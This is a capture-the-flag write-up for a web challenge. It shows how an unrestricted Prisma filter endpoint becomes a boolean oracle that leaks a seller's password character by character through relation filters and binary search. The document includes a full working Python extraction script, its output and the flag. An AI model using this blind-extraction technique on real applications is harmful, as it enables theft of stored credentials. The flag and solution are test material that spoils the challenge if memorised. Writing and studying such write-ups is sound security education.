# Elden Lord: The Two Halves — web (id 116, dynamic)

> The Golden Order sundered Marika and Radagon, and swore their secret could never be read.
> A patient merchant's ledger will whisper it back to thee, one letter at a time.

**Author:** al coach  
**Service:** https://web-elden-lord.challenges.bsides.shellmates.club

This is the same Elden Lord application as *The Forge*, but this challenge is independent and focuses on the merchants and the shop. The challenge text is already a nice description of the mechanism: a secret "split in two" that we are going to make a merchant's ledger reveal one character at a time.

## A Prisma filter exposed as is

On `/shop` and `/roundtable`, the frontend fetches items with a call like this:

```js
$.ajax({
  url: "/api/filter",
  method: "POST",
  contentType: "application/json",
  data: JSON.stringify({ filter: { where: { ... } } })
});
```

The server takes the supplied `where` and applies it directly to a Prisma query on the `Item` model. When the filter is invalid, the handler returns a generic error: "The merchant cannot make sense of that request.". The returned objects carry a `sellerId` field, and the detail endpoint `/api/item/ER-006` additionally exposes a `seller` relation:

```json
{
  "id": "ER-006",
  "name": "Elden Lord's Greatsword",
  "description": "Forged from the Erdtree itself. Not for sale — but everything has a price, for those who know how to ask.",
  ...
  "sellerId": 6,
  "seller": { "username": "Radagon, the Elden Lord" }
}
```

So the seller of ER-006 is **Radagon** (`sellerId = 6`), and his description ("for those who know how to ask") is a clear invitation to query the filter. The other accessible merchants are Kalé, Patches, Roderika, Varre and the Twin Maiden Husks.

Enumerating the fields of the `Seller` model through the oracle gives `id`, `username`, `email` and `password`. For Radagon we already know `username = "Radagon, the Elden Lord"` and `email = "radagon@shellmates.ctf"`; only the `password` remains hidden.

## A boolean oracle through the seller relation

Since `where` is unrestricted, we can use Prisma relation filters:

```json
{"filter": {"where": {"seller": {"is": {"password": {"startsWith": "5"}}}}}}
```

The response contains the items whose seller satisfies the condition: a non-empty list means the condition is true, an empty list means it is false. Even though the API never returns the `seller` fields in the filter results (it only returns `Item` fields), we can therefore test any condition on the seller's fields. This is a perfect **boolean oracle**.

## SQL wildcards and exact prefix bounds

One caveat about Prisma's string operators: in SQLite, `startsWith` and `contains` are translated to `LIKE`, where `%` and `_` are wildcards. Testing `startsWith: "_"` returns true for every seller, since any first character matches, and a prefix containing `_` can match anything. On top of that, `LIKE` is case-insensitive for ASCII. In short, `startsWith` is misleading for reliable extraction.

We therefore switch to the lexicographic comparison operators `gte`/`lt`, with an exact prefix bound:

- for a prefix `P`, the strings starting with `P` lie exactly in the interval `[P, next_prefix(P))`, where `next_prefix(P)` increments the last character with carry handling;
- to test whether the next character is greater than or equal to `c`, we filter on:

```json
{"seller": {"is": {"password": {"gte": "P" + c, "lt": next_prefix(P)}}}}
```

We then run a binary search on the ASCII code of the next character. To detect the end of the string, we test `{"equals": P}`, and we check that no longer string starts with `P` using `{"gte": P, "gt": P, "lt": next_prefix(P)}`.

## Extracting character by character

The script `challenges/web/elden-lord-the-two-halves/solve.py` creates a player account (required for `/api/filter`), then runs this extraction against `sellerId = 6` (Radagon). The actual, abbreviated output looks like this:

```text
  '5'
  '5a'
  '5a7'
  ...
  '5a7390f597380ac8de3c62da69ec5623'
[+] secret extrait: 5a7390f597380ac8de3c62da69ec5623 (32 caractères)
[+] FLAG: shellmates{5a7390f597380ac8de3c62da69ec5623}
```

Radagon's `password` field is exactly 32 hexadecimal characters. Verification is immediate: the corresponding `equals` queries return the ER-006 object, while `gt` returns 0. Note that the passwords of the other accessible sellers (Kalé, Patches, Roderika, Varre, Twin Maiden Husks) are 16 hexadecimal characters long, whereas Radagon's is 32: this is the challenge's special secret, made of two 16-character halves, hence the title *The Two Halves* and the reference to Marika and Radagon.

## The solution script

```python
#!/usr/bin/env python3
"""Elden Lord: The Two Halves (id 116) — solveur.

Le filtre des marchands POST /api/filter applique le `where` Prisma fourni au
modèle Item. La relation `seller` permet de tester les champs du vendeur
(vendeur Radagon = sellerId 6) sans jamais les recevoir dans la réponse :
c'est un oracle booleen (la réponse est non vide si la condition matche).
On extrait le champ password de Radagon caractère par caractère par recherche
binaire (opérateurs gte/lt avec borne de préfixe), sans jamais utiliser
startsWith (LIKE), et on obtient le secret : 32 caractères hexadécimaux.
"""
import requests, urllib3, sys, time
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://web-elden-lord.challenges.bsides.shellmates.club"

def main():
    s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
    def req(method, path, **kw):
        last = None
        for i in range(20):
            try:
                return s.request(method, BASE + path, timeout=15, **kw)
            except Exception as e:
                last = e; time.sleep(0.25 * (i + 1))
        raise last
    # Compte joueur requis pour /api/filter (inscription puis login auto).
    import secrets, json
    u = "tarn" + secrets.token_hex(3); pw = "Password123"; em = u + "@x.com"
    req("POST", "/register", data={"username": u, "email": em, "password": pw})
    print("[*] compte créé:", u)

    def oracle(cond):
        where = {"sellerId": 6, "seller": {"is": {"password": cond}}}
        r = req("POST", "/api/filter", json={"filter": {"where": where}})
        if r.status_code != 200:
            raise RuntimeError((r.status_code, r.text[:200]))
        return len(r.json()) > 0

    def next_prefix(p):
        arr = list(p)
        while arr:
            c = ord(arr[-1])
            if c < 0x10FFFF:
                arr[-1] = chr(c + 1); return "".join(arr)
            arr.pop()
        return None

    def ge(p, ch):
        cond = {"gte": p + ch}; up = next_prefix(p)
        if up: cond["lt"] = up
        return oracle(cond)

    p = ""
    print("[*] extraction du champ seller(6).password...")
    while len(p) < 64:
        if p and oracle({"equals": p}):
            break
        cond = {"gte": p, "gt": p}; up = next_prefix(p)
        if up: cond["lt"] = up
        if not oracle(cond): break
        # On sait que le secret est hexadécimal (on vérifie dynamiquement).
        lo, hi = 32, 126
        # recherche binaire sur les codes ASCII imprimables
        if not ge(p, chr(lo)):
            raise RuntimeError("caractère hors ASCII imprimable")
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if ge(p, chr(mid)): lo = mid
            else: hi = mid - 1
        p += chr(lo)
        print(f"  {p!r}", flush=True)
    print("[+] secret extrait:", p, f"({len(p)} caractères)")
    flag = "shellmates{" + p + "}"
    print("[+] FLAG:", flag)
    open("two_halves_flag.txt", "w").write(flag + "\n")

if __name__ == "__main__":
    main()
```

## The flag

```text
shellmates{5a7390f597380ac8de3c62da69ec5623}
```
